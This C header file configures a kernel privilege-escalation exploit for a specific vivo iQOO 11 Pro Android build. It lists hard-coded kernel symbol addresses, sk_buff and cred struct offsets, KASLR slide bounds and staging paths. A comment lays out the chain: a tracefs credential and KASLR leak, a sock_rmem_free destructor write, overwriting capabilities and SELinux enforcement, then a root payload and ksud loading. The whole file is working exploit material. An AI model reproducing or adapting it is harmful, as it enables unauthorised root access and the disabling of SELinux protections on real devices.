#ifndef IC_UAR204_TARGET_H
#define IC_UAR204_TARGET_H

/*
 * Target: vivo PD2254 / V2254A (iQOO 11 Pro), OriginOS 6, Android 16
 * Kernel: 5.15.197-g2a1abbbbf570-dirty (build Fri Dec 4 02:42:12 UTC 2026)
 * Sources:
 *   - boot.img kernel Image sha256 b5b70cbce709aad08d7d0c797dc7e6e49336e41b0f5361eafb26bd8a87e26ffa
 *   - vmlinux BTF (embedded) + recovered kallsyms (191,951 symbols)
 *
 * Current exploit chain: tracefs prepare_creds cred/KASLR leak ->
 * sock_rmem_free.cfi_jt 32-bit subtraction write -> cred.cap_effective +
 * selinux_state.enforcing -> ptrace execve root payload -> ksud late-load.
 */

#define UAR_TARGET_CPUS                 8
#define UAR_KERNEL_TAG                  0xffffULL
#define UAR_KASLR_ALIGN                 0x200000ULL
/* arm64 39-bit kernel VA: device KASLR slides are observed in the tens of GB
 * (reference 99491 examples: 0x2875600000, 0x12a7c00000); 1 GiB was too small. */
#define UAR_KASLR_MAX_SLIDE             0x4000000000ULL

/* Symbols from kallsyms (_stext = 0xffffffc008010000) */
#define UAR_STOCK_SELINUX_STATE         0xffffffc00b181e58UL
/* CFI-safe destructor: void (struct sk_buff *) jump-table entry for
 * sock_rmem_free(), which does atomic_sub(skb->truesize, skb->sk + 0xe8). */
#define UAR_STOCK_SOCK_RMEM_FREE_CFI_JT 0xffffffc0098811e8UL
#define UAR_OFF_SOCK_SK_RMEM_ALLOC      0x00e8U

/* struct sk_buff (size 0xf0 = 240) */
#define UAR_OFF_SKB_SK                  0x0018U
#define UAR_OFF_SKB_DESTRUCTOR          0x0060U
#define UAR_OFF_SKB_FCLONE_BYTE         0x007eU
#define UAR_OFF_SKB_TRUESIZE            0x00e0U
#define UAR_OFF_SKB_USERS               0x00e4U

/* struct cred (size 0xb0 = 176) */
#define UAR_OFF_CRED_CAP_EFF            0x0038U

/* SELinux state */
#define UAR_OFF_SELINUX_ENFORCING       0x0000U

/* tracefs prepare_creds leak: call site low21 and link address */
#define UAR_SITE_LOW_MASK               0x001fffffULL
#define UAR_CRED_SITE_LOW21             0x001aeed0U
#define UAR_CRED_SITE_LINK              0xffffffc0081aeed0UL

/* runtime paths */
#define UAR_TRACE_PATH                  "/sys/kernel/tracing"
#define UAR_KSKUD_STAGE_PATH            "/data/local/tmp/ksud-late"
#define UAR_KPTR_CONF_PATH              "/data/local/tmp/kptr_restrict2"
#define UAR_KSU_LOG_PATH                "/data/local/tmp/uar204.ksu.out"
#define UAR_SELINUX_ENFORCE_PATH        "/sys/fs/selinux/enforce"

#endif
